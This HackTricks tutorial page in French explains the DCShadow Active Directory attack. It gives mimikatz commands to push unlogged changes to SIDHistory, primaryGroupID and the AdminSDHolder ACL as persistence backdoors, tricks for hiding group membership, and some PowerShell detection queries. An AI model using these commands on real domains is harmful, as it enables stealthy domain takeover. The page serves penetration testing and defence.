# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informations de base

Il enregistre un **nouveau contrôleur de domaine** dans l’AD et l’utilise pour **modifier des attributs** (SIDHistory, SPN…) sur des objets spécifiés **sans** laisser de **journaux** concernant les **modifications**. Vous **devez disposer des privilèges DA** et vous trouver dans le **domaine racine**.\
Notez que si vous utilisez des données incorrectes, des journaux plutôt gênants apparaîtront.<sup>[[2]](#references)</sup>

Pour effectuer l’attaque, vous avez besoin de deux instances de mimikatz. L’une d’elles démarre les serveurs RPC avec les privilèges SYSTEM (vous devez indiquer ici les modifications à effectuer), et l’autre instance sert à pousser les valeurs :

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Notez que **`elevate::token`** ne fonctionnera pas dans la session `mimikatz1`, car cela élève les privilèges du thread, alors que nous devons élever le **privilège du processus**.\
Vous pouvez également sélectionner un objet « LDAP » : `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Vous pouvez pousser les modifications en tant que DA ou avec un utilisateur disposant des autorisations minimales suivantes :

- Sur l’**objet de domaine** :
  - _DS-Install-Replica_ (Ajouter/supprimer un réplica dans le domaine)
  - _DS-Replication-Manage-Topology_ (Gérer la topologie de réplication)
  - _DS-Replication-Synchronize_ (Synchronisation de la réplication)
- L’**objet Sites** (et ses enfants) dans le **conteneur Configuration** :
  - _Créer un enfant et supprimer un enfant_
- L’objet de l’**ordinateur enregistré en tant que contrôleur de domaine** :
  - _WriteProperty_ (et non Write)
- L’**objet cible** :
  - _WriteProperty_ (et non Write)

Vous pouvez utiliser [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) pour accorder ces privilèges à un utilisateur sans privilèges (notez que cela laissera des journaux). Cette approche est beaucoup plus restrictive que de disposer des privilèges DA.\
Par exemple : `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Cela signifie que le nom d’utilisateur _**student1**_ , lorsqu’il est connecté à la machine _**mcorp-student1**_ , dispose des autorisations DCShadow sur l’objet _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Utiliser DCShadow pour créer des portes dérobées

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Abus du groupe principal, lacunes d’énumération et détection

- `primaryGroupID` est un attribut distinct de la liste des groupes `member`. DCShadow/DSInternals peut l’écrire directement (par exemple, définir `primaryGroupID=512` pour **Admins du domaine**) sans appliquer les contrôles de LSASS sur la machine, mais AD **déplace** tout de même l’utilisateur : la modification du PGID retire toujours l’appartenance au groupe principal précédent (même comportement pour tout groupe cible), vous ne pouvez donc pas conserver l’appartenance à l’ancien groupe principal.<sup>[[1]](#references)</sup>
- Les outils par défaut empêchent de retirer un utilisateur de son groupe principal actuel (`ADUC`, `Remove-ADGroupMember`), si bien que la modification du PGID nécessite généralement des écritures directes dans l’annuaire (DCShadow/`Set-ADDBPrimaryGroup`).
- La génération des rapports d’appartenance est incohérente :
  - **Incluent** les membres dérivés du groupe principal : `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center.
  - **Omettent** les membres dérivés du groupe principal : `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit inspectant `member`, `Get-ADUser <user> -Properties memberOf`.
- Les vérifications récursives peuvent omettre les membres du groupe principal si le **groupe principal est lui-même imbriqué** (par exemple, si le PGID de l’utilisateur pointe vers un groupe imbriqué dans Domain Admins) ; `Get-ADGroupMember -Recursive` ou les filtres récursifs LDAP ne renverront pas cet utilisateur, à moins que la récursion ne résolve explicitement les groupes principaux.
- Astuces DACL : les attaquants peuvent **refuser ReadProperty** sur `primaryGroupID` pour l’utilisateur (ou sur l’attribut de groupe `member` pour les groupes non protégés par AdminSDHolder), masquant ainsi l’appartenance effective à la plupart des requêtes PowerShell ; `net group` continuera de résoudre l’appartenance. Les groupes protégés par AdminSDHolder réinitialiseront ces refus.

Exemples de détection et de surveillance :

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Vérifiez les groupes privilégiés en comparant les résultats de `Get-ADGroupMember` à ceux de `Get-ADGroup -Properties member` ou d’ADSI Edit, afin de détecter les divergences introduites par `primaryGroupID` ou des attributs masqués.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - Accorder des autorisations DCShadow avec DCShadow (sans journaux d’autorisations modifiées)

Nous devons ajouter les ACE suivantes à la fin, avec le SID de notre utilisateur :<sup>[[2]](#references)</sup>

- Sur l’objet domaine :
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- Sur l’objet ordinateur de l’attaquant : `(A;;WP;;;UserSID)`
- Sur l’objet utilisateur cible : `(A;;WP;;;UserSID)`
- Sur l’objet Sites dans le conteneur Configuration : `(A;CI;CCDC;;;UserSID)`

Pour obtenir l’ACE actuelle d’un objet : `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

Dans ce cas, vous devez effectuer **plusieurs modifications**, et pas une seule. Dans la **session mimikatz1** (serveur RPC), utilisez le paramètre **`/stack` pour chaque modification**. Vous devez ensuite utiliser **`/push`** une seule fois pour appliquer toutes les modifications empilées depuis le serveur malveillant.

[**Pour en savoir plus sur DCShadow sur ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [TrustedSec - Aventures autour du comportement, des rapports et de l’exploitation des groupes principaux](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Article sur DCShadow sur ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
